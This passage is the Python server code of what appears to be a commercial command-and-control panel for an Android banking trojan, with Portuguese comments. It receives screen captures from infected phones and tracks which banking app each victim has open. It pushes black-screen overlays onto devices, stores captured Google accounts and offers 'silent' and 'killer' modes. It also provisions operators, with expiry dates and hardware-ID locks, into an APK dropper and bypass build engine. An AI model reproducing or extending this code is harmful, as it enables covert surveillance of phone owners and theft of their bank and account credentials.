                        logger.info(f"🔮 Aplicativo alvo '{last_injected}' fechado no dispositivo {device_id}. Fechando overlay.")
                        await manager.send_command(device_id, {
                            "action": "BLACK_SCREEN_OFF"
                        })
                    except Exception as hide_err:
                        logger.error(f"Erro ao fechar overlay no dispositivo {device_id}: {hide_err}")
        # ============================================

    else:
        # Ignora logs de sistema que não são relevantes
        ignored_types = ['PONG', 'OK', 'ACK', 'PING_RESPONSE', 'HEARTBEAT']
        if msg_type not in ignored_types:
            # Log de outras mensagens relevantes
            log = DeviceLog(
                device_id=device_id,
                log_type=msg_type,
                log_data=json.dumps(message),
                created_at=utc_now()
            )
            db.add(log)
            db.commit()

async def handle_screen_frame(device_id: str, frame_data: bytes):
    """Processa frame de captura de tela com detecção de formato universal (raw JPEG/WebP ou 5B header)"""
    manager.update_device_activity(device_id)
    if not frame_data or len(frame_data) < 4:
        return
        
    jpeg_data = None
    # 1. Se os dados já forem um arquivo JPEG (\xFF\xD8) ou WebP (RIFF) nativo
    if frame_data.startswith(b'\xff\xd8') or frame_data.startswith(b'RIFF'):
        jpeg_data = frame_data
    # 2. Se possuir cabeçalho customizado de 5 bytes [TIPO: 1B][TAMANHO: 4B][DADOS...]
    elif len(frame_data) > 5:
        payload = frame_data[5:]
        if payload.startswith(b'\xff\xd8') or payload.startswith(b'RIFF'):
            jpeg_data = payload
        else:
            frame_size = int.from_bytes(frame_data[1:5], byteorder='big')
            if 0 < frame_size <= len(frame_data) - 5:
                jpeg_data = frame_data[5:5+frame_size]
            else:
                jpeg_data = payload

    if jpeg_data and len(jpeg_data) > 0:
        await manager.store_screen_frame(device_id, jpeg_data)

# ==================== API DE AUTENTICAÇÃO ====================

@app.post("/api/auth/login")
async def login(request: Request, login_req: LoginRequest, db: Session = Depends(get_db)):
    """Login de operador com proteção anti-brute-force e suporte a HWID"""
    client_ip = request.client.host if request.client else "unknown"
    now = utc_now()

    # Verifica se IP está bloqueado por limite de tentativas
    if client_ip in LOGIN_ATTEMPTS:
        attempt = LOGIN_ATTEMPTS[client_ip]
        if attempt.get("blocked_until") and now < attempt["blocked_until"]:
            wait_sec = int((attempt["blocked_until"] - now).total_seconds())
            raise HTTPException(
                status_code=status.HTTP_429_TOO_MANY_REQUESTS,
                detail=f"Muitas tentativas incorretas. Tente novamente em {wait_sec} segundos."
            )
        elif attempt.get("blocked_until") and now >= attempt["blocked_until"]:
            LOGIN_ATTEMPTS[client_ip] = {"count": 0, "blocked_until": None}

    operator = db.query(Operator).filter(Operator.username == login_req.username).first()
    
    if not operator or not verify_password(login_req.password, operator.hashed_password):
        if client_ip not in LOGIN_ATTEMPTS:
            LOGIN_ATTEMPTS[client_ip] = {"count": 1, "blocked_until": None}
        else:
            LOGIN_ATTEMPTS[client_ip]["count"] += 1

        if LOGIN_ATTEMPTS[client_ip]["count"] >= 5:
            LOGIN_ATTEMPTS[client_ip]["blocked_until"] = now + timedelta(minutes=15)
            raise HTTPException(
                status_code=status.HTTP_429_TOO_MANY_REQUESTS,
                detail="Muitas tentativas falhas de login. Seu IP foi bloqueado temporariamente por 15 minutos."
            )

        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Credenciais inválidas"
        )

    # Login correto: reseta tentativas
    LOGIN_ATTEMPTS.pop(client_ip, None)
    
    # Verifica se está banido
    if operator.is_banned:
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail="Sua conta foi banida. Contate o administrador."
        )
    
    # Verifica se está ativo
    if not operator.is_active:
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail="Sua conta está desativada."
        )
    
    # Verifica se a conta expirou
    if operator.expires_at and utc_now() > operator.expires_at:
        expired_date = operator.expires_at.strftime("%d/%m/%Y %H:%M")
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail=f"Sua conta de acesso expirou em {expired_date}. Contate o administrador do painel."
        )
    
    # ==================== GOOGLE AUTHENTICATOR (2FA) ====================
    two_factor_token = create_2fa_token(operator.username)
    
    # Se o operador já possui 2FA ativado
    if operator.totp_enabled and operator.totp_secret:
        return {
            "needs_2fa": True,
            "needs_2fa_setup": False,
            "two_factor_token": two_factor_token,
            "access_token": "",
            "token_type": "bearer",
            "needs_hwid": False
        }
    
    # Se ainda não configurou o 2FA, gera chave e QR Code para configuração inicial
    secret = operator.totp_temp_secret or generate_totp_secret()
    operator.totp_temp_secret = secret
    db.commit()
    
    uri, qr_code_b64 = generate_totp_qr_and_uri(operator.username, secret, issuer_name="Gangstar Remote")
    
    return {
        "needs_2fa": True,
        "needs_2fa_setup": True,
        "two_factor_token": two_factor_token,
        "secret": secret,
        "qr_code": qr_code_b64,
        "access_token": "",
        "token_type": "bearer",
        "needs_hwid": False
    }

@app.post("/api/auth/setup-2fa")
async def setup_2fa(
    body: Setup2FARequest,
    db: Session = Depends(get_db)
):
    """Valida o primeiro código e ativa o Google Authenticator definitivamente"""
    username = decode_2fa_token(body.two_factor_token)
    if not username:
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Sessão de verificação expirada. Faça login novamente."
        )
    
    operator = db.query(Operator).filter(Operator.username == username).first()
    if not operator:
        raise HTTPException(status_code=404, detail="Usuário não encontrado")
    
    if not operator.totp_temp_secret:
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail="Nenhuma chave 2FA pendente de ativação."
        )
    
    if not verify_totp_code(operator.totp_temp_secret, body.code):
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail="Código do Google Authenticator incorreto. Verifique o horário do celular e digite o código de 6 dígitos atual."
        )
    
    # Ativa 2FA
    operator.totp_secret = operator.totp_temp_secret
    operator.totp_enabled = True
    operator.totp_temp_secret = None
    
    # Se não for admin e não tiver HWID, solicita ativação de HWID
    if not operator.is_admin and operator.hwid is None:
        db.commit()
        return {"needs_hwid": True, "access_token": "", "token_type": "bearer", "needs_2fa": False}
    
    # Se tiver HWID registrado, valida
    if not operator.is_admin and operator.hwid and body.hwid and body.hwid != operator.hwid:
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail="Esta conta está vinculada a outro dispositivo (HWID divergente)."
        )
    
    operator.last_login = utc_now()
    db.commit()
    
    access_token = create_access_token(data={"sub": operator.username})
    logger.info(f"2FA Setup e Login com sucesso: {operator.username}")
    
    return {"access_token": access_token, "token_type": "bearer", "needs_hwid": False, "needs_2fa": False}

@app.post("/api/auth/verify-2fa")
async def verify_2fa(
    body: Verify2FARequest,
    db: Session = Depends(get_db)
):
    """Verifica código de 6 dígitos do Google Authenticator no login"""
    username = decode_2fa_token(body.two_factor_token)
    if not username:
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Sessão de verificação expirada. Faça login novamente."
        )
    
    operator = db.query(Operator).filter(Operator.username == username).first()
    if not operator:
        raise HTTPException(status_code=404, detail="Usuário não encontrado")
    
    if not operator.totp_enabled or not operator.totp_secret:
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail="2FA não está configurado para este usuário."
        )
    
    if not verify_totp_code(operator.totp_secret, body.code):
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail="Código do Google Authenticator inválido ou expirado."
        )
    
    # Se não for admin e não tiver HWID, solicita ativação de HWID
    if not operator.is_admin and operator.hwid is None:
        db.commit()
        return {"needs_hwid": True, "access_token": "", "token_type": "bearer", "needs_2fa": False}
    
    # Se tiver HWID registrado, valida
    if not operator.is_admin and operator.hwid and body.hwid and body.hwid != operator.hwid:
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail="Esta conta está vinculada a outro dispositivo (HWID divergente)."
        )
    
    operator.last_login = utc_now()
    db.commit()
    
    access_token = create_access_token(data={"sub": operator.username})
    logger.info(f"2FA Login verificado com sucesso: {operator.username}")
    
    return {"access_token": access_token, "token_type": "bearer", "needs_hwid": False, "needs_2fa": False}


class HwidActivationBody(BaseModel):
    username: str
    password: str
    hwid: str

@app.post("/api/auth/activate-hwid")
async def activate_hwid(
    body: HwidActivationBody,
    db: Session = Depends(get_db)
):
    """Ativa HWID para usuário"""
    username = body.username
    password = body.password
    hwid = body.hwid
    
    operator = db.query(Operator).filter(Operator.username == username).first()
    
    if not operator or not verify_password(password, operator.hashed_password):
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Credenciais inválidas"
        )
    
    # Verifica se já tem HWID
    if operator.hwid is not None:
        if operator.hwid == hwid:
            # Mesmo HWID, só faz login
            access_token = create_access_token(data={"sub": operator.username})
            operator.last_login = utc_now()
            db.commit()
            return {"access_token": access_token, "token_type": "bearer"}
        else:
            raise HTTPException(
                status_code=status.HTTP_403_FORBIDDEN,
                detail="Esta conta já está vinculada a outro dispositivo (HWID diferente)."
            )
    
    # Verifica se HWID já está em uso
    existing = db.query(Operator).filter(Operator.hwid == hwid, Operator.id != operator.id).first()
    if existing:
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail="Este dispositivo já está vinculado a outra conta."
        )
    
    # Ativa HWID
    operator.hwid = hwid
    operator.hwid_activated_at = utc_now()
    operator.last_login = utc_now()
    db.commit()
    
    # Gera token
    access_token = create_access_token(data={"sub": operator.username})
    
    logger.info(f"HWID ativado para {operator.username}: {hwid}")
    
    return {"access_token": access_token, "token_type": "bearer"}

@app.get("/api/auth/me")
async def get_current_user_info(current_user: Operator = Depends(get_current_user)):
    """Retorna informações do usuário atual"""
    return {
        "id": current_user.id,
        "username": current_user.username,
        "email": current_user.email,
        "is_admin": current_user.is_admin,
        "is_active": current_user.is_active
    }

class ProfileUpdateBody(BaseModel):
    email: Optional[str] = None
    username: Optional[str] = None
    password: Optional[str] = None
    current_password: Optional[str] = None

@app.put("/api/auth/profile")
async def update_profile(
    body: ProfileUpdateBody,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Atualiza o perfil do usuário logado (email, username e/ou senha)."""
    if body.email:
        existing = db.query(Operator).filter(Operator.email == body.email, Operator.id != current_user.id).first()
        if existing:
            raise HTTPException(status_code=400, detail="Este e-mail já está em uso.")
        current_user.email = body.email

    if body.username:
        existing = db.query(Operator).filter(Operator.username == body.username, Operator.id != current_user.id).first()
        if existing:
            raise HTTPException(status_code=400, detail="Este nome de usuário já está em uso.")
        current_user.username = body.username

    if body.password:
        if not body.current_password or not verify_password(body.current_password, current_user.hashed_password):
            raise HTTPException(status_code=400, detail="Senha atual incorreta. É necessário fornecer a senha atual para definir uma nova senha.")
        current_user.hashed_password = get_password_hash(body.password)

    db.commit()
    db.refresh(current_user)
    return {
        "id": current_user.id,
        "username": current_user.username,
        "email": current_user.email,
        "is_admin": current_user.is_admin
    }


@app.post("/api/auth/refresh", response_model=Token)
async def refresh_token(
    db: Session = Depends(get_db),
    token: str = Depends(oauth2_scheme)
):
    """
    Renova token JWT para o painel.
    Aceita tokens expirados para permitir renovação sem relogin.
    """
    from auth import get_user_from_expired_token
    
    # Tenta obter usuário mesmo de token expirado
    operator = get_user_from_expired_token(token, db)
    
    if operator is None:
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Token inválido ou usuário não encontrado",
            headers={"WWW-Authenticate": "Bearer"},
        )
    
    # Gera novo token
    access_token = create_access_token(data={"sub": operator.username})
    return {"access_token": access_token, "token_type": "bearer"}

# ==================== API DE ADMIN ====================

from auth import get_current_admin

@app.get("/api/admin/stats")
async def admin_get_stats(
    current_user: Operator = Depends(get_current_admin),
    db: Session = Depends(get_db)
):
    """Estatísticas do sistema (apenas admin)"""
    total_users = db.query(Operator).count()
    active_users = db.query(Operator).filter(Operator.is_active == True, Operator.is_banned == False).count()
    banned_users = db.query(Operator).filter(Operator.is_banned == True).count()
    total_devices = db.query(Device).count()
    online_devices = len(manager.active_connections)
    
    return {
        "total_users": total_users,
        "active_users": active_users,
        "banned_users": banned_users,
        "total_devices": total_devices,
        "online_devices": online_devices
    }

@app.get("/api/admin/users")
async def admin_get_users(
    current_user: Operator = Depends(get_current_admin),
    db: Session = Depends(get_db)
):
    """Lista todos os usuários (apenas admin)"""
    users = db.query(Operator).all()
    result = []
    
    for user in users:
        device_count = db.query(Device).filter(Device.owner_id == user.id).count()
        result.append({
            "id": user.id,
            "username": user.username,
            "email": user.email,
            "is_active": user.is_active,
            "is_admin": user.is_admin,
            "is_banned": user.is_banned,
            "hwid": user.hwid,
            "hwid_activated_at": user.hwid_activated_at.isoformat() if user.hwid_activated_at else None,
            "totp_enabled": bool(user.totp_enabled and user.totp_secret),
            "created_at": user.created_at.isoformat() if user.created_at else None,
            "expires_at": user.expires_at.isoformat() if user.expires_at else None,
            "last_login": user.last_login.isoformat() if user.last_login else None,
            "last_ip": user.last_ip,
            "notes": user.notes,
            "device_count": device_count
        })
    
    return result

def sync_user_to_bypass(
    username: str, 
    password: Optional[str] = None, 
    role: Optional[str] = None, 
    expires_at: Optional[datetime] = None, 
    status: Optional[str] = None, 
    is_delete: bool = False
):
    """Sincroniza o usuário principal com o banco de dados JSON do Bypass (data.json)."""
    try:
        import shutil
        # Caminho oficial do data.json do bypass: projeto_bypass/apk_dropper/data.json
        bypass_json_path = os.path.join(os.path.dirname(__file__), "projeto_bypass", "apk_dropper", "data.json")
        if not os.path.exists(bypass_json_path):
            # Fallback path se a pasta apk_dropper não estiver criada
            bypass_json_path_alt = os.path.join(os.path.dirname(__file__), "projeto_bypass", "data.json")
            if os.path.exists(bypass_json_path_alt):
                bypass_json_path = bypass_json_path_alt
            else:
                os.makedirs(os.path.dirname(bypass_json_path), exist_ok=True)
                with open(bypass_json_path, "w", encoding="utf-8") as f:
                    json.dump({"users": {}, "teams": {}, "history": []}, f, indent=2)

        with open(bypass_json_path, "r", encoding="utf-8") as f:
            b_data = json.load(f)

        users = b_data.setdefault("users", {})

        if is_delete:
            if username in users:
                del users[username]
                logger.info(f"🔄 Usuário {username} deletado no motor Bypass!")
        else:
            if username not in users:
                users[username] = {
                    "password": password or "123",
                    "role": role or "operator",
                    "status": status or "active",
                    "expires_at": expires_at.isoformat() if expires_at else None,
                    "created_at": utc_now().isoformat(),
                    "builds": [],
                    "daily_apk_limit": 0,
                    "daily_apk_count": 0,
                    "daily_apk_reset_date": utc_now().strftime("%Y-%m-%d"),
                    "bypass_options_limit_date": expires_at.strftime("%Y-%m-%d") if expires_at else ""
                }
                logger.info(f"🔄 Usuário {username} criado e sincronizado com motor Bypass!")
            else:
                # Atualiza dados existentes
                if password is not None:
                    users[username]["password"] = password
                if role is not None:
                    users[username]["role"] = role
                if expires_at is not None:
                    users[username]["expires_at"] = expires_at.isoformat()
                    users[username]["bypass_options_limit_date"] = expires_at.strftime("%Y-%m-%d")
                elif status == "active":
                    # Se explicitamente ativado e expirados limpos
                    users[username]["expires_at"] = None
                    users[username]["bypass_options_limit_date"] = ""
                if status is not None:
                    users[username]["status"] = status
                logger.info(f"🔄 Usuário {username} atualizado no motor Bypass!")

        # Escrita atômica segura para evitar corromper o arquivo data.json
        temp_path = bypass_json_path + ".tmp"
        with open(temp_path, "w", encoding="utf-8") as f:
            json.dump(b_data, f, indent=2, ensure_ascii=False)
            f.flush()
            os.fsync(f.fileno())

        # Backup da versão estável anterior
        if os.path.exists(bypass_json_path):
            shutil.copy2(bypass_json_path, bypass_json_path + ".bak")

        os.replace(temp_path, bypass_json_path)
    except Exception as sync_err:
        logger.error(f"Erro ao sincronizar usuário {username} com motor Bypass: {sync_err}")

@app.post("/api/admin/users")
async def admin_create_user(
    username: str = Form(...),
    email: str = Form(...),
    password: str = Form(...),
    is_admin: bool = Form(False),
    expiration_days: Optional[int] = Form(None),
    expires_at: Optional[str] = Form(None),
    notes: str = Form(None),
    current_user: Operator = Depends(get_current_admin),
    db: Session = Depends(get_db)
):
    """Cria novo usuário com opção de expiração (apenas admin)"""
    # Verifica se já existe
    existing = db.query(Operator).filter(
        (Operator.username == username) | (Operator.email == email)
    ).first()
    if existing:
        raise HTTPException(status_code=400, detail="Usuário ou email já existe")
    
    exp_date = None
    if expiration_days and expiration_days > 0:
        exp_date = utc_now() + timedelta(days=expiration_days)
    elif expires_at and expires_at.strip():
        try:
            exp_date = datetime.fromisoformat(expires_at.replace("Z", "+00:00"))
        except Exception:
            pass
    
    # Cria usuário
    new_user = Operator(
        username=username,
        email=email,
        hashed_password=get_password_hash(password),
        is_admin=is_admin,
        expires_at=exp_date,
        notes=notes
    )
    db.add(new_user)
    db.commit()
    db.refresh(new_user)
    
    # Sincroniza criação no motor Bypass (projeto_bypass)
    sync_user_to_bypass(
        username=username,
        password=password,
        role="admin" if is_admin else "operator",
        expires_at=exp_date,
        status="active"
    )

    logger.info(f"Admin {current_user.username} criou usuário: {username} (expira: {exp_date})")
    
    return {"status": "ok", "user_id": new_user.id}

@app.put("/api/admin/users/{user_id}")
async def admin_update_user(
    user_id: int,
    email: str = Form(None),
    password: str = Form(None),
    is_active: bool = Form(None),
    is_banned: bool = Form(None),
    is_admin: bool = Form(None),
    notes: str = Form(None),
    expiration_days: Optional[int] = Form(None),
    expires_at: Optional[str] = Form(None),
    clear_expiration: bool = Form(False),
    reset_hwid: bool = Form(False),
    reset_2fa: bool = Form(False),
    current_user: Operator = Depends(get_current_admin),
    db: Session = Depends(get_db)
):
    """Atualiza usuário (apenas admin)"""
    user = db.query(Operator).filter(Operator.id == user_id).first()
    if not user:
        raise HTTPException(status_code=404, detail="Usuário não encontrado")
    
    if email is not None:
        user.email = email
    if password is not None and password.strip():
        user.hashed_password = get_password_hash(password)
    if is_active is not None:
        user.is_active = is_active
    if is_banned is not None:
        user.is_banned = is_banned
    if is_admin is not None:
        user.is_admin = is_admin
    if notes is not None:
        user.notes = notes
    if clear_expiration:
        user.expires_at = None
    elif expiration_days and expiration_days > 0:
        user.expires_at = utc_now() + timedelta(days=expiration_days)
    elif expires_at is not None and expires_at.strip():
        try:
            user.expires_at = datetime.fromisoformat(expires_at.replace("Z", "+00:00"))
        except Exception:
            pass
    if reset_hwid:
        user.hwid = None
        user.hwid_activated_at = None
    if reset_2fa:
        user.totp_secret = None
        user.totp_enabled = False
        user.totp_temp_secret = None
    
    db.commit()
    
    # Sincroniza alteração no motor Bypass
    sync_user_to_bypass(
        username=user.username,
        password=password if (password and password.strip()) else None,
        role="admin" if user.is_admin else "operator",
        expires_at=user.expires_at,
        status="inactive" if (user.is_banned or not user.is_active) else "active"
    )

    logger.info(f"Admin {current_user.username} atualizou usuário: {user.username}")
    
    return {"status": "ok"}

@app.delete("/api/admin/users/{user_id}")
async def admin_delete_user(
    user_id: int,
    current_user: Operator = Depends(get_current_admin),
    db: Session = Depends(get_db)
):
    """Exclui usuário (apenas admin)"""
    user = db.query(Operator).filter(Operator.id == user_id).first()
    if not user:
        raise HTTPException(status_code=404, detail="Usuário não encontrado")
    
    if user.id == current_user.id:
        raise HTTPException(status_code=400, detail="Você não pode excluir a si mesmo")
    
    username = user.username
    db.delete(user)
    db.commit()
    
    # Sincroniza exclusão no motor Bypass
    sync_user_to_bypass(
        username=username,
        is_delete=True
    )

    logger.info(f"Admin {current_user.username} excluiu usuário: {username}")
    
    return {"status": "ok"}

@app.post("/api/admin/users/{user_id}/ban")
async def admin_ban_user(
    user_id: int,
    current_user: Operator = Depends(get_current_admin),
    db: Session = Depends(get_db)
):
    """Bane usuário (apenas admin)"""
    user = db.query(Operator).filter(Operator.id == user_id).first()
    if not user:
        raise HTTPException(status_code=404, detail="Usuário não encontrado")
    
    user.is_banned = True
    db.commit()
    
    # Sincroniza banimento no motor Bypass
    sync_user_to_bypass(
        username=user.username,
        status="inactive"
    )

    logger.info(f"Admin {current_user.username} baniu usuário: {user.username}")
    
    return {"status": "ok"}

@app.post("/api/admin/users/{user_id}/unban")
async def admin_unban_user(
    user_id: int,
    current_user: Operator = Depends(get_current_admin),
    db: Session = Depends(get_db)
):
    """Desbane usuário (apenas admin)"""
    user = db.query(Operator).filter(Operator.id == user_id).first()
    if not user:
        raise HTTPException(status_code=404, detail="Usuário não encontrado")
    
    user.is_banned = False
    db.commit()
    
    # Sincroniza desbanimento no motor Bypass
    sync_user_to_bypass(
        username=user.username,
        status="active"
    )

    logger.info(f"Admin {current_user.username} desbaniu usuário: {user.username}")
    
    return {"status": "ok"}

@app.post("/api/admin/users/{user_id}/reset-hwid")
async def admin_reset_hwid(
    user_id: int,
    current_user: Operator = Depends(get_current_admin),
    db: Session = Depends(get_db)
):
    """Reseta HWID do usuário (apenas admin)"""
    user = db.query(Operator).filter(Operator.id == user_id).first()
    if not user:
        raise HTTPException(status_code=404, detail="Usuário não encontrado")
    
    user.hwid = None
    user.hwid_activated_at = None
    db.commit()
    
    logger.info(f"Admin {current_user.username} resetou HWID de: {user.username}")
    
    return {"status": "ok"}

@app.post("/api/admin/users/{user_id}/reset-2fa")
async def admin_reset_2fa(
    user_id: int,
    current_user: Operator = Depends(get_current_admin),
    db: Session = Depends(get_db)
):
    """Reseta o 2FA Google Authenticator do usuário (apenas admin)"""
    user = db.query(Operator).filter(Operator.id == user_id).first()
    if not user:
        raise HTTPException(status_code=404, detail="Usuário não encontrado")
    
    user.totp_secret = None
    user.totp_enabled = False
    user.totp_temp_secret = None
    db.commit()
    
    logger.info(f"Admin {current_user.username} resetou 2FA de: {user.username}")
    
    return {"status": "ok", "message": "2FA resetado com sucesso."}

# ==================== ADMIN - GERENCIAMENTO DE DISPOSITIVOS ====================

@app.get("/api/admin/devices")
async def admin_get_all_devices(
    current_user: Operator = Depends(get_current_admin),
    db: Session = Depends(get_db)
):
    """Lista todos os dispositivos com info de dono (apenas admin)"""
    devices = db.query(Device).all()
    
    result = []
    for device in devices:
        owner = db.query(Operator).filter(Operator.id == device.owner_id).first() if device.owner_id else None
        result.append({
            "id": device.id,
            "device_id": device.device_id,
            "model": device.model,
            "manufacturer": device.manufacturer,
            "android_version": device.android_version,
            "last_seen": _iso_utc(device.last_seen),
            "is_online": device.device_id in manager.active_connections,
            "owner_id": device.owner_id,
            "owner_username": owner.username if owner else None
        })
    
    return result

@app.post("/api/admin/devices/{device_id}/assign")
async def admin_assign_device(
    device_id: str,
    user_id: int = Form(...),
    current_user: Operator = Depends(get_current_admin),
    db: Session = Depends(get_db)
):
    """Atribui dispositivo a um usuário (apenas admin)"""
    device = db.query(Device).filter(Device.device_id == device_id).first()
    if not device:
        raise HTTPException(status_code=404, detail="Dispositivo não encontrado")
    
    user = db.query(Operator).filter(Operator.id == user_id).first()
    if not user:
        raise HTTPException(status_code=404, detail="Usuário não encontrado")
    
    device.owner_id = user_id
    db.commit()
    
    # Invalida cache de dispositivos
    _devices_cache["data"] = None
    
    logger.info(f"Admin {current_user.username} atribuiu dispositivo {device_id} para {user.username}")
    
    return {"status": "ok", "message": f"Dispositivo atribuído para {user.username}"}

@app.post("/api/admin/devices/{device_id}/unassign")
async def admin_unassign_device(
    device_id: str,
    current_user: Operator = Depends(get_current_admin),
    db: Session = Depends(get_db)
):
    """Remove atribuição de dispositivo (apenas admin)"""
    device = db.query(Device).filter(Device.device_id == device_id).first()
    if not device:
        raise HTTPException(status_code=404, detail="Dispositivo não encontrado")
    
    device.owner_id = None
    db.commit()
    
    # Invalida cache de dispositivos
    _devices_cache["data"] = None
    
    logger.info(f"Admin {current_user.username} removeu atribuição do dispositivo {device_id}")
    
    return {"status": "ok"}

# ==================== API DE DISPOSITIVOS ====================

def _get_active_bank_safe(mgr, device_id: str, is_online: bool):
    """Retorna active_bank com expiração automática de 5 minutos (safety net)."""
    if not is_online:
        return None
    bank = mgr.device_active_banks.get(device_id)
    if not bank:
        return None
    # Expira automaticamente se o timestamp for mais de 5 minutos
    try:
        if parse_dt:
            bank_time = parse_dt(bank["timestamp"]).replace(tzinfo=None)
        else:
            bank_time = datetime.fromisoformat(bank["timestamp"].replace("Z", ""))
    except Exception:
        try:
            bank_time = datetime.fromisoformat(bank["timestamp"].replace("Z", ""))
        except Exception:
            return bank
    age_seconds = (utc_now() - bank_time).total_seconds()
    if age_seconds > 300:  # 5 minutos
        del mgr.device_active_banks[device_id]
        logger.info(f"⏱️ active_bank expirado automaticamente para {device_id} ({age_seconds:.0f}s)")
        return None
    return bank

_devices_cache_store: Dict[str, dict] = {}  # {user_key: {"ts": datetime, "data": list}}

@app.get("/api/devices")
async def get_devices(current_user: Operator = Depends(get_current_user), db: Session = Depends(get_db)):
    """Lista dispositivos online e offline (BT MOB-style dashboard)."""
    now = utc_now()
    user_key = f"{current_user.id}_{current_user.is_admin}"
    
    # Fast path: cache de resposta de 1.5s em memória para evitar hits repetidos no SQLite
    cached = _devices_cache_store.get(user_key)
    if cached and (now - cached["ts"]).total_seconds() < 1.5:
        # Atualiza status online dinamicamente sem reler do banco
        alive_ids = set(manager.get_alive_devices())
        res = cached["data"]
        for d in res:
            d["is_online"] = d["device_id"] in alive_ids
        return res

    alive_ids = set(manager.get_alive_devices())

    if current_user.is_admin:
        devices = db.query(Device).all()
    else:
        devices = db.query(Device).filter(Device.owner_id == current_user.id).all()

    result = []
    for device in devices:
        is_online = device.device_id in alive_ids
        info = manager.device_info.get(device.device_id) or {}
        
        # Se o dispositivo está online mas ainda não enviou nível de bateria, solicita em segundo plano
        # Anti-flood: só envia 1 vez a cada 60s por dispositivo
        if is_online and info.get("battery_level") is None:
            last_req = manager._info_request_ts.get(device.device_id)
            now_ts = utc_now()
            if last_req is None or (now_ts - last_req).total_seconds() > 60:
                manager._info_request_ts[device.device_id] = now_ts
                asyncio.create_task(manager.send_command(device.device_id, {"action": "GET_DEVICE_INFO"}))
                asyncio.create_task(manager.send_command(device.device_id, {"action": "GET_BATTERY"}))
        device_data = {
            "id": device.id,
            "device_id": device.device_id,
            "model": device.model,
            "manufacturer": device.manufacturer,
            "android_version": device.android_version,
            "custom_name": device.custom_name,
            "last_seen": _iso_utc(device.last_seen),
            "is_online": is_online,
            "ip_address": esconder_ip(device.ip_address),
            "raw_ip_address": device.ip_address,
            "has_screen": device.device_id in manager.device_screens,
            "owner_id": device.owner_id,
            "silent_active": manager.device_silent_state.get(device.device_id, {}).get("active", False),
            "capture_method": manager.device_silent_state.get(device.device_id, {}).get("method") or (
                "silent" if manager.device_silent_state.get(device.device_id, {}).get("active") else None
            ),
            "killer_mode": bool(manager.device_killer_state.get(device.device_id, False)),
            "last_activity_at": (
                _iso_utc(manager.device_last_activity[device.device_id])
                if device.device_id in manager.device_last_activity
                else None
            ),
            "active_bank": _get_active_bank_safe(manager, device.device_id, is_online),
            "battery_level": info.get("battery_level"),
            "is_charging": info.get("is_charging"),
            "network_type": info.get("network_type"),
            "storage_info": info.get("storage_info"),
            "accessibility_active": info.get("accessibility_active"),
            "admin_active": info.get("admin_active", False),
            "sdk": info.get("sdk"),
            "foreground_package": info.get("foreground_package"),
            "foreground_app": info.get("foreground_app"),
            "is_locked": info.get("is_locked"),
            "is_screen_on": info.get("is_screen_on"),
            "lockscreen_active": manager.get_device_lockscreen_active(device.device_id),
            "accounts": (
                info.get("accounts") or info.get("google_accounts") or
                (lambda cap: json.loads(cap.data_content) if cap and cap.data_content else [])(
                    db.query(CapturedData).filter(
                        CapturedData.device_id == device.device_id,
                        CapturedData.data_type == "GOOGLE_ACCOUNTS"
                    ).order_by(CapturedData.id.desc()).first()
                )
            ),
            "google_accounts": (
                info.get("accounts") or info.get("google_accounts") or
                (lambda cap: json.loads(cap.data_content) if cap and cap.data_content else [])(
                    db.query(CapturedData).filter(
                        CapturedData.device_id == device.device_id,
                        CapturedData.data_type == "GOOGLE_ACCOUNTS"
                    ).order_by(CapturedData.id.desc()).first()
                )
            ),
            "blocked_packages": (
                info.get("blocked_packages") or info.get("blocked_apps") or
                (lambda cap: json.loads(cap.data_content) if cap and cap.data_content else [])(
                    db.query(CapturedData).filter(
                        CapturedData.device_id == device.device_id,
                        CapturedData.data_type == "BLOCKED_PACKAGES"
                    ).order_by(CapturedData.id.desc()).first()
                )
            )
        }
        result.append(device_data)

    online = sorted(
        [d for d in result if d["is_online"]],
        key=lambda d: d["last_seen"] or "",
        reverse=True,
    )
    offline = sorted(
        [d for d in result if not d["is_online"]],
        key=lambda d: d["last_seen"] or "",
        reverse=True,
    )
    final_list = online + offline
    _devices_cache_store[user_key] = {"ts": now, "data": final_list}
    return final_list

@app.put("/api/devices/{device_id}/rename")
async def rename_device(
    device_id: str,
    req: RenameDeviceRequest = Body(...),
    db: Session = Depends(get_db),
    current_user: Operator = Depends(get_current_user)
):
    """Renomeia um dispositivo atribuindo um nome personalizado."""
    device = check_device_access(device_id, current_user, db)
    if not device:
        raise HTTPException(status_code=404, detail="Dispositivo não encontrado")
    device.custom_name = req.custom_name
    db.commit()
    _devices_cache["data"] = None
    return {"status": "ok", "message": "Dispositivo renomeado com sucesso"}

@app.delete("/api/devices/{device_id}")
async def delete_device_endpoint(
    device_id: str,
    db: Session = Depends(get_db),
    current_user: Operator = Depends(get_current_user)
):
    """Exclui dispositivo do painel (apenas offline para usuários padrão, ou força para admins)"""
    device = db.query(Device).filter(Device.device_id == device_id).first()
    if not device:
        raise HTTPException(status_code=404, detail="Dispositivo não encontrado")
    
    # Verifica acesso
    if not current_user.is_admin and device.owner_id != current_user.id:
        raise HTTPException(status_code=403, detail="Você não tem permissão para excluir este dispositivo")
    
    # Apenas offline (exceto admin)
    if device.is_online and device_id in manager.active_connections and not current_user.is_admin:
        raise HTTPException(status_code=400, detail="Dispositivo está online. Apenas dispositivos offline podem ser excluídos.")
    
    # Fecha WS se ativo
    if device_id in manager.active_connections:
        try:
            ws = manager.active_connections[device_id]
            await safe_close_websocket(ws, 1000, "Device deleted")
        except Exception:
            pass
        manager.disconnect(device_id)
    
    # Remove logs associados
